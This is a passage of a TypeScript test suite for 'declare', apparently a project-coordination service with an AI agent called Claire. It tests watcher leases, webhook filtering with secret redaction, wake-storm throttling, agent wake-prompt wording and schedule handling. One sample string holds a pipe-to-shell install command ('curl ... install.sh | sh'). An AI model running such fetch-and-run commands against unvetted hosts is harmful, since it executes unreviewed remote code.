              const pid = String(args[0]);
              const wid = String(args[1]);
              const row = stateRows.get(pid);
              if (row && row.active_watcher_id === wid) {
                row.active_watcher_id = null;
                row.active_watcher_label = null;
                row.connected_at = null;
                row.last_seen_at = null;
                return { success: true, meta: { changes: 1 } };
              }
              return { success: true, meta: { changes: 0 } };
            }
            return { success: true, meta: { changes: 0 } };
          },
        });
        return { bind: (...args: unknown[]) => exec(args) };
      },
    } as unknown as D1Database;

    const t0 = 1_700_000_000_000;
    expect(await listConnectedAgentWatchers(db, "prj_1", t0)).toHaveLength(0);

    // First watcher claims the project cleanly
    const claimed = await claimProjectWatcher(db, {
      projectId: "prj_1",
      watcherId: "machine-a",
      label: "laptop-a",
      now: t0,
    });
    expect(claimed.claimed).toBe(true);
    expect(await listConnectedAgentWatchers(db, "prj_1", t0 + 10_000)).toHaveLength(1);

    // Second watcher is rejected while machine-a is alive
    const blocked = await claimProjectWatcher(db, {
      projectId: "prj_1",
      watcherId: "machine-b",
      label: "desktop-b",
      now: t0 + 15_000,
    });
    expect(blocked.claimed).toBe(false);
    expect(blocked.activeWatcher?.watcherId).toBe("machine-a");

    // Server-side ack advances cursor monotonically
    expect(await ackProjectWakeEvents(db, "prj_1", 12)).toBe(12);
    expect(await ackProjectWakeEvents(db, "prj_1", 5)).toBe(12);

    // Takeover hands the lease to machine-b while preserving ackedEventId
    const taken = await claimProjectWatcher(db, {
      projectId: "prj_1",
      watcherId: "machine-b",
      label: "desktop-b",
      takeover: true,
      now: t0 + 20_000,
    });
    expect(taken.claimed).toBe(true);
    expect(taken.state.ackedEventId).toBe(12);

    // Evicted machine-a heartbeat returns false
    expect(
      await heartbeatProjectWatcher(db, {
        projectId: "prj_1",
        watcherId: "machine-a",
        label: "laptop-a",
        now: t0 + 25_000,
      }),
    ).toBe(false);
    expect(
      await heartbeatProjectWatcher(db, {
        projectId: "prj_1",
        watcherId: "machine-b",
        label: "desktop-b",
        now: t0 + 25_000,
      }),
    ).toBe(true);

    // Stale after TTL
    expect(await listConnectedAgentWatchers(db, "prj_1", t0 + 120_000)).toHaveLength(0);

    // Release clears active watcher while keeping ackedEventId intact
    expect(await releaseProjectWatcher(db, "prj_1", "machine-a")).toBe(false);
    expect(await releaseProjectWatcher(db, "prj_1", "machine-b")).toBe(true);
    expect(await releaseProjectWatcher(db, "prj_1", "machine-b")).toBe(false);
    expect(await listConnectedAgentWatchers(db, "prj_1", t0 + 30_000)).toHaveLength(0);
    expect((await getProjectAgentState(db, "prj_1")).ackedEventId).toBe(12);
  });

  it("supports log-only webhook filters ({ log: true, notify: false }) with secret scrubbing", async () => {
    const code = `
      main = (body, my_secret) => {
        if (body.kind == "push") {
          return { log: true, notify: false, summary: "Push to main (" + my_secret + ")", sha: body.sha }
        }
        return { notify: false }
      }
    `;
    const logOnly = await executeWebhookSafescriptFilter({
      code,
      request: {
        method: "POST",
        headers: {},
        body: { kind: "push", sha: "abc123" },
        rawBody: JSON.stringify({ kind: "push", sha: "abc123" }),
      },
      vaultSecrets: [
        { name: "MY_SECRET", value: "top_secret_val_999", hosts: ["api.github.com"] },
      ],
    });
    expect(logOnly.notify).toBe(false);
    expect(logOnly.log).toBe(true);
    expect(logOnly.summary).toBe("Push to main ([redacted])");
    expect(logOnly.payload?.sha).toBe("abc123");

    const dropped = await executeWebhookSafescriptFilter({
      code,
      request: {
        method: "POST",
        headers: {},
        body: { kind: "ping" },
        rawBody: JSON.stringify({ kind: "ping" }),
      },
      vaultSecrets: [],
    });
    expect(dropped).toEqual({
      notify: false,
      log: false,
      summary: null,
      payload: null,
    });
  });

  it("sanitizes and validates externally injected event payloads", () => {
    const ok = sanitizeInjectedEventInput(
      {
        summary: "  Deployed v1.4 to production  ",
        action: "Deploy Finished!",
        actor: "github-actions",
        targetType: "release",
        targetId: "v1.4",
        metadata: { sha: "abc123" },
        wake: true,
      },
      "uri@example.com",
    );
    expect(ok).toEqual({
      ok: true,
      value: {
        summary: "Deployed v1.4 to production",
        action: "deploy_finished",
        actor: "github-actions",
        targetType: "release",
        targetId: "v1.4",
        metadata: { sha: "abc123" },
        wake: true,
      },
    });

    const defaults = sanitizeInjectedEventInput(
      { summary: "Nightly backup finished" },
      "uri@example.com",
    );
    expect(defaults).toEqual({
      ok: true,
      value: {
        summary: "Nightly backup finished",
        action: "external.event",
        actor: "uri@example.com",
        targetType: null,
        targetId: null,
        metadata: null,
        wake: false,
      },
    });

    expect(sanitizeInjectedEventInput({ summary: "   " }, "ext")).toEqual({
      ok: false,
      error: "summary is required",
    });
    expect(
      sanitizeInjectedEventInput({ summary: "hi", metadata: ["nope"] }, "ext"),
    ).toEqual({
      ok: false,
      error: "metadata must be a JSON object",
    });
    expect(
      sanitizeInjectedEventInput(
        { summary: "hi", metadata: { blob: "x".repeat(9000) } },
        "ext",
      ),
    ).toMatchObject({ ok: false });
  });

  it("renders /llms.txt from SKILL.md without frontmatter and with live instance origin", () => {
    const sampleSkill = `---
name: declare
description: Test skill
---

# declare — Test

Install: \`curl -fsSL https://your-declare-url/install.sh | sh\`
Login: \`dcl login --url https://your-declare-url --token dcl_...\`
`;
    const rendered = buildLlmsTxt(sampleSkill, "https://declare.uriv.me/");
    expect(rendered).not.toContain("name: declare");
    expect(rendered).not.toContain("https://your-declare-url");
    expect(rendered).toContain("https://declare.uriv.me/cli/SKILL.md");
    expect(rendered).toContain("curl -fsSL https://declare.uriv.me/install.sh | sh");
    expect(rendered).toContain("dcl login --url https://declare.uriv.me --token dcl_...");
  });

  it("updates an existing webhook filter in-place and validates Safescript syntax", async () => {
    const row: Record<string, unknown> = {
      id: "whk_1",
      project_id: "prj_1",
      name: "github",
      token_prefix: "whk_abc12345",
      filter_code: null,
      secret_name: null,
      signature_header: null,
      created_by: "uri@example.com",
      last_triggered_at: null,
      trigger_count: 10,
      created_at: 1000,
      updated_at: 1000,
    };
    const db = {
      prepare(sql: string) {
        const exec = (args: unknown[]) => ({
          async first() {
            if (sql.includes("FROM project_webhooks") && args[0] === "whk_1" && args[1] === "prj_1") {
              return { ...row };
            }
            return null;
          },
          async run() {
            if (sql.includes("UPDATE project_webhooks")) {
              row.name = args[0];
              row.filter_code = args[1];
              row.secret_name = args[2];
              row.signature_header = args[3];
              row.updated_at = args[4];
            }
            return { success: true, meta: { changes: 1 } };
          },
        });
        return { bind: (...args: unknown[]) => exec(args) };
      },
    } as unknown as D1Database;

    const updated = await updateProjectWebhook(db, {
      projectId: "prj_1",
      webhookId: "whk_1",
      filterCode: 'main = (body) => { return { notify: false } }',
    });
    expect(updated?.filterCode).toBe('main = (body) => { return { notify: false } }');
    expect(updated?.tokenPrefix).toBe("whk_abc12345");

    await expect(
      updateProjectWebhook(db, {
        projectId: "prj_1",
        webhookId: "whk_1",
        filterCode: "helper = () => { return 1 }",
      }),
    ).rejects.toThrow(/main/);

    expect(
      await updateProjectWebhook(db, {
        projectId: "prj_missing",
        webhookId: "whk_missing",
        filterCode: 'main = (body) => { return { notify: false } }',
      }),
    ).toBeNull();
  });

  it("throttles noisy webhook/external wake storms and alerts Claire once per cooldown", async () => {
    const events: Array<{
      project_id: string;
      actor: string;
      kind: string;
      created_at: number;
    }> = [];
    const db = {
      prepare(sql: string) {
        return {
          bind(projectId: string, actor: string, since: number) {
            return {
              async first() {
                const isStormQuery = sql.includes("kind = 'wake.storm_detected'");
                const cnt = events.filter(
                  (e) =>
                    e.project_id === projectId &&
                    e.actor === actor &&
                    e.created_at >= since &&
                    (isStormQuery
                      ? e.kind === "wake.storm_detected"
                      : e.kind !== "wake.storm_detected"),
                ).length;
                return { cnt };
              },
            };
          },
        };
      },
    } as unknown as D1Database;

    const now = 1_700_000_000_000;
    for (let i = 0; i < 5; i += 1) {
      events.push({
        project_id: "prj_1",
        actor: "webhook:github",
        kind: "webhook.received",
        created_at: now - i * 30_000,
      });
    }
    expect(
      await checkExternalWakeStorm(db, {
        projectId: "prj_1",
        actor: "webhook:github",
        now,
      }),
    ).toEqual({ throttled: false, recentCount: 5, shouldAlert: false });

    // 6th wake crosses threshold -> throttled + alert Claire once
    events.push({
      project_id: "prj_1",
      actor: "webhook:github",
      kind: "webhook.received",
      created_at: now - 10_000,
    });
    expect(
      await checkExternalWakeStorm(db, {
        projectId: "prj_1",
        actor: "webhook:github",
        now,
      }),
    ).toEqual({ throttled: true, recentCount: 6, shouldAlert: true });

    // Once alert is recorded, further storm hits stay throttled without re-alerting during cooldown
    events.push({
      project_id: "prj_1",
      actor: "webhook:github",
      kind: "wake.storm_detected",
      created_at: now,
    });
    expect(
      await checkExternalWakeStorm(db, {
        projectId: "prj_1",
        actor: "webhook:github",
        now: now + 60_000,
      }),
    ).toEqual({ throttled: true, recentCount: 6, shouldAlert: false });

    // Wake prompt highlights token-efficiency priority when a storm alert is present
    const prompt = buildWakePrompt("prj_1", [
      {
        id: 99,
        projectId: "prj_1",
        kind: "wake.storm_detected",
        actor: "webhook:github",
        summary: 'Spammy webhook "github" throttled',
        payload: null,
        createdAt: now,
      },
    ]);
    expect(prompt).toContain("PRIORITY (token efficiency)");
    expect(prompt).toContain("dcl webhook update");
  });

  it("instructs Claire on formula-based numeric uncached token budgets, prioritization, and self-timing in wake prompt and SKILL.md", () => {
    const prompt = buildWakePrompt("prj_1", [
      {
        id: 10,
        projectId: "prj_1",
        kind: "manual.ping",
        actor: "owner@example.com",
        summary: "Manual ping",
        payload: null,
        createdAt: 1000,
      },
    ]);
    expect(prompt).toContain("dcl usage --project prj_1");
    expect(prompt).toContain("most important, highest-impact items first");
    expect(prompt).toContain("numeric daily uncached token budget");
    expect(prompt).toContain("uncachedTokens = inputTokens + outputTokens");
    expect(prompt).toContain("never Low/Medium/High or Light/Steady/Fast labels");
    expect(prompt).toContain("last24h.uncachedTokens");
    expect(prompt).toContain("last7d.uncachedTokensPerDay");
    expect(prompt).toContain("--wait-hours");
    expect(prompt).toContain("dcl schedule create --in-hours");
    expect(prompt).not.toContain("expected work pace");

    const skillMd = readFileSync(
      resolve(process.cwd(), "skills/declare/SKILL.md"),
      "utf8",
    );
    expect(skillMd).toContain("dcl usage");
    expect(skillMd).toContain("uncachedTokens = inputTokens + outputTokens");
    expect(skillMd).toContain("cachedTokens = cacheReadTokens + cacheWriteTokens");
    expect(skillMd).toContain("uncachedTokensPerHour");
    expect(skillMd).toContain("uncachedTokensPerDay");
    expect(skillMd).toContain("avgUncachedTokensPerTurn");
    expect(skillMd).toContain("Set a numeric uncached token budget with the owner");
    expect(skillMd).toContain("Low / Medium / High");
    expect(skillMd).toContain("Light / Steady / Fast");
    expect(skillMd).toContain("Do the most important things first");
    expect(skillMd).toContain("Time yourself into the future if uncached token burn exceeds budget");
    expect(skillMd).toContain("--wait-hours");
    expect(skillMd).toContain("--in-hours");
    expect(skillMd).not.toContain("Fast pace, Steady pace, Light pace");
    expect(skillMd).not.toContain("Set pace expectations with the owner");
  });

  it("instructs Claire not to write relative-time prose in living docs via wake prompt and SKILL.md", () => {
    const prompt = buildWakePrompt("prj_1", [
      {
        id: 11,
        projectId: "prj_1",
        kind: "manual.ping",
        actor: "owner@example.com",
        summary: "Manual ping",
        payload: null,
        createdAt: 1000,
      },
    ]);
    expect(prompt).toContain("in the last 7 days");
    expect(prompt).toContain("{{live_...}}");
    expect(prompt).toContain("explicit calendar dates");

    const skillMd = readFileSync(
      resolve(process.cwd(), "skills/declare/SKILL.md"),
      "utf8",
    );
    expect(skillMd).toContain("No relative-time or self-expiring facts in document prose");
    expect(skillMd).toContain("in the last 7 days");
    expect(skillMd).toContain("{{live_...}}");
    expect(skillMd).toContain("explicit absolute calendar dates");
  });

  it("instructs Claire to split independent drafts and decisions into separate small issues via wake prompt and SKILL.md", () => {
    const prompt = buildWakePrompt("prj_1", [
      {
        id: 12,
        projectId: "prj_1",
        kind: "manual.ping",
        actor: "owner@example.com",
        summary: "Manual ping",
        payload: null,
        createdAt: 1000,
      },
    ]);
    expect(prompt).toContain("never bundle multiple independent drafts");
    expect(prompt).toContain("one item per issue");

    const skillMd = readFileSync(
      resolve(process.cwd(), "skills/declare/SKILL.md"),
      "utf8",
    );
    expect(skillMd).toContain("One item per human issue — split, never bundle");
    expect(skillMd).toContain("one small issue per item");
  });

  it("instructs Claire to own non-webhook external waits with --wait-hours backoff instead of punting reminders to humans", () => {
    const skillMd = readFileSync(
      resolve(process.cwd(), "skills/declare/SKILL.md"),
      "utf8",
    );
    expect(skillMd).toContain("Own non-webhook external waits instead of punting reminders to humans");
    expect(skillMd).toContain("dcl issue reassign <N> bot --wait-hours <N>");
  });

  it("instructs Claire to prefer OpenCode browse CLI and lazily open a setup issue when the browser extension is not connected", () => {
    const prompt = buildWakePrompt("prj_1", [
      {
        id: 13,
        projectId: "prj_1",
        kind: "manual.ping",
        actor: "owner@example.com",
        summary: "Check live landing page",
        payload: null,
        createdAt: 1000,
      },
    ]);
    expect(prompt).toContain("OpenCode `browse` CLI");
    expect(prompt).toContain("browse status --json");
    expect(prompt).toContain("https://chromewebstore.google.com/detail/mfnicocicmmlkpjnaffgihfjhdgjkdjg");
    expect(prompt).toContain("browse pair");
    expect(prompt).toContain("browse handoff");

    const skillMd = readFileSync(
      resolve(process.cwd(), "skills/declare/SKILL.md"),
      "utf8",
    );
    expect(skillMd).toContain("Real Browser Automation (`browse` — OpenCode Browser Extension)");
    expect(skillMd).toContain("Always prefer `browse` CLI over default/built-in agent browsers");
    expect(skillMd).toContain("browse status --json");
    expect(skillMd).toContain("https://chromewebstore.google.com/detail/mfnicocicmmlkpjnaffgihfjhdgjkdjg");
    expect(skillMd).toContain("browse pair");
    expect(skillMd).toContain("Never hang unattended turns on `browse handoff`");
  });

  it("supports one-shot future schedules (clamped, auto-deleted on fire) alongside recurring schedules", async () => {
    const scheduleRows = new Map<string, Record<string, unknown>>();
    const db = {
      prepare(sql: string) {
        const exec = (args: unknown[]) => ({
          async run() {
            if (sql.includes("INSERT INTO project_schedules")) {
              scheduleRows.set(String(args[0]), {
                id: args[0],
                project_id: args[1],
                name: args[2],
                prompt: args[3],
                interval_minutes: args[4],
                next_run_at: args[5],
                last_run_at: null,
                enabled: 1,
                created_by: args[6],
                created_at: args[7],
                updated_at: args[8],
              });
            } else if (sql.includes("UPDATE project_schedules")) {
              const row = scheduleRows.get(String(args[3]));
              if (row) {
                row.last_run_at = args[0];
                row.next_run_at = args[1];
                row.updated_at = args[2];
              }
            } else if (sql.includes("DELETE FROM project_schedules WHERE id = ?")) {
              scheduleRows.delete(String(args[0]));
            }
            return { success: true, meta: { changes: 1 } };
          },
        });
        return { bind: (...args: unknown[]) => exec(args) };
      },
    } as unknown as D1Database;

    const now = 1_700_000_000_000;
    const oneShot = await createProjectSchedule(db, {
      projectId: "prj_1",
      name: "Resume later",
      prompt: "Continue lower-priority backlog",
      oneShot: true,
      delayMinutes: 1, // clamps to MIN_SCHEDULE_INTERVAL_MINUTES (5m)
      createdBy: "claire",
      now,
    });
    expect(oneShot.intervalMinutes).toBe(0);
    expect(oneShot.oneShot).toBe(true);
    expect(oneShot.nextRunAt).toBe(now + 5 * 60_000);
    expect(scheduleRows.has(oneShot.id)).toBe(true);

    // Firing one-shot schedule deletes it automatically
    const afterOneShot = await advanceProjectSchedule(db, oneShot, now + 5 * 60_000);
    expect(afterOneShot).toBeNull();
    expect(scheduleRows.has(oneShot.id)).toBe(false);

    // Recurring schedule stays and advances nextRunAt
    const recurring = await createProjectSchedule(db, {
      projectId: "prj_1",
      name: "Daily check",
      prompt: "Check metrics",
      intervalMinutes: 60,
      createdBy: "claire",
      now,
    });
    expect(recurring.oneShot).toBeUndefined();
    const afterRecurring = await advanceProjectSchedule(db, recurring, now + 60 * 60_000);
    expect(afterRecurring).toBe(now + 120 * 60_000);
    expect(scheduleRows.has(recurring.id)).toBe(true);

    // Upper clamp [30d] on one-shot firstRunAt
    const farOneShot = await createProjectSchedule(db, {
      projectId: "prj_1",
      name: "Far wakeup",
      prompt: "Check again",
      oneShot: true,
      firstRunAt: now + 90 * 24 * 60 * 60_000,
      createdBy: "claire",
      now,
    });
    expect(farOneShot.nextRunAt).toBe(now + 30 * 24 * 60 * 60_000);
  });

  it("builds schedule creation payloads cleanly for recurring and one-shot CLI flags", () => {
    expect(
      buildScheduleCreateBody({
        name: "Daily check",
        prompt: "Check metrics",
        every: "1440",
      }),
    ).toEqual({
      name: "Daily check",
      prompt: "Check metrics",
      intervalMinutes: 1440,
    });

    expect(
      buildScheduleCreateBody({
        name: "Pace pause",
        prompt: "Resume backlog",
        "in-hours": "12",
      }),
    ).toEqual({
      name: "Pace pause",
      prompt: "Resume backlog",
      oneShot: true,
      inHours: 12,
    });

    expect(
      buildScheduleCreateBody({
        name: "Quick pause",
        prompt: "Recheck",
        "in-minutes": "30",
      }),
    ).toEqual({
      name: "Quick pause",
      prompt: "Recheck",
      oneShot: true,
      delayMinutes: 30,
    });

    expect(
      buildScheduleCreateBody({
        name: "Morning check",
        prompt: "Resume",
        at: "2026-12-17T08:00:00Z",
        once: true,
      }),
    ).toEqual({
      name: "Morning check",
      prompt: "Resume",
      oneShot: true,
      firstRunAt: "2026-12-17T08:00:00Z",
    });
  });

  it("auto-syncs SKILL.md from the declare server with throttling, ETag, and validation", async () => {
    const dir = mkdtempSync(join(tmpdir(), "declare-skill-sync-"));
    try {
      const targetPath = join(dir, "skills", "declare", "SKILL.md");
      const validV1 = `---\nname: declare\ndescription: test\n---\n\n# declare\n\n${"a".repeat(220)}\n`;
      const validV2 = `---\nname: declare\ndescription: test v2\n---\n\n# declare\n\n${"b".repeat(220)}\n`;

      expect(isValidDeclareSkillMarkdown(validV1)).toBe(true);
      expect(isValidDeclareSkillMarkdown("<html>404 Not Found</html>")).toBe(false);

      const seenHeaders: Array<Record<string, string>> = [];
      let mode: "v1" | "304" | "html" | "v2" = "v1";
      const fetchImpl = (async (_url: string | URL | Request, init?: RequestInit) => {
        seenHeaders.push((init?.headers as Record<string, string>) ?? {});
        if (mode === "304") {
          return new Response(null, { status: 304 });
        }
        if (mode === "html") {
          return new Response("<html><body>error</body></html>", { status: 200 });
        }
        const body = mode === "v1" ? validV1 : validV2;
        const etag = mode === "v1" ? '"etag-v1"' : '"etag-v2"';
        return new Response(body, { status: 200, headers: { etag } });
      }) as typeof fetch;

      const state: SkillSyncState = { lastCheckedAt: 0, etag: null, revision: 0 };

      // 1. Initial sync writes file and bumps revision
      const r1 = await syncSkillFromServer({
        baseUrl: "https://declare.example.com/",
        targetPath,
        state,
        force: true,
        now: 1_000,
        fetchImpl,
      });
      expect(r1).toEqual({ checked: true, updated: true });
      expect(readFileSync(targetPath, "utf8")).toBe(validV1);
      expect(state.revision).toBe(1);
      expect(state.etag).toBe('"etag-v1"');

      // 2. Within minIntervalMs -> skipped without network call
      const r2 = await syncSkillFromServer({
        baseUrl: "https://declare.example.com",
        targetPath,
        state,
        now: 2_000,
        minIntervalMs: 60_000,
        fetchImpl,
      });
      expect(r2).toEqual({ checked: false, updated: false });
      expect(seenHeaders).toHaveLength(1);

      // 3. After interval, sends If-None-Match and honors 304
      mode = "304";
      const r3 = await syncSkillFromServer({
        baseUrl: "https://declare.example.com",
        targetPath,
        state,
        now: 70_000,
        minIntervalMs: 60_000,
        fetchImpl,
      });
      expect(r3).toEqual({ checked: true, updated: false });
      expect(seenHeaders[1]?.["If-None-Match"]).toBe('"etag-v1"');
      expect(state.revision).toBe(1);

      // 4. Invalid HTML response never overwrites existing valid skill
      mode = "html";
      const r4 = await syncSkillFromServer({
        baseUrl: "https://declare.example.com",
        targetPath,
        state,
        now: 140_000,
        minIntervalMs: 60_000,
        fetchImpl,
      });
      expect(r4.updated).toBe(false);
      expect(r4.error).toContain("Invalid SKILL.md");
      expect(readFileSync(targetPath, "utf8")).toBe(validV1);

      // 5. New valid skill updates file and bumps revision
      mode = "v2";
      const r5 = await syncSkillFromServer({
        baseUrl: "https://declare.example.com",
        targetPath,
        state,
        now: 210_000,
        minIntervalMs: 60_000,
        fetchImpl,
      });
      expect(r5).toEqual({ checked: true, updated: true });
      expect(readFileSync(targetPath, "utf8")).toBe(validV2);
      expect(state.revision).toBe(2);
      expect(state.etag).toBe('"etag-v2"');

      // 6. Existing identical file on disk does not bump revision
      writeFileSync(targetPath, validV2, "utf8");
      const freshState: SkillSyncState = { lastCheckedAt: 0, etag: null, revision: 0 };
      const r6 = await syncSkillFromServer({
        baseUrl: "https://declare.example.com",
        targetPath,
        state: freshState,
        force: true,
        now: 220_000,
        fetchImpl,
      });
      expect(r6).toEqual({ checked: true, updated: false });
      expect(freshState.revision).toBe(0);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it("notifies an existing thread in buildWakePrompt when SKILL.md was updated", () => {
    const events = [
      {
        id: 21,
        projectId: "prj_1",
        kind: "manual.ping",
        actor: "owner@example.com",
        summary: "Manual ping",
        payload: null,
        createdAt: 1000,
      },
    ];
    const normal = buildWakePrompt("prj_1", events, {
      isNewThread: false,
      skillPath: "/tmp/SKILL.md",
      skillUpdated: false,
    });
    expect(normal).not.toContain("just updated from the server");

    const updated = buildWakePrompt("prj_1", events, {
      isNewThread: false,
      skillPath: "/tmp/SKILL.md",
      skillUpdated: true,
    });
    expect(updated).toContain("`/tmp/SKILL.md` was just updated from the server");

    const updatedInline = buildWakePrompt("prj_1", events, {
      isNewThread: false,
      skillPath: "/tmp/SKILL.md",
      inlineSkillText: "# updated skill body",
      skillUpdated: true,
    });
    expect(updatedInline).toContain("updated from the server");
    expect(updatedInline).toContain("# updated skill body");
  });
});
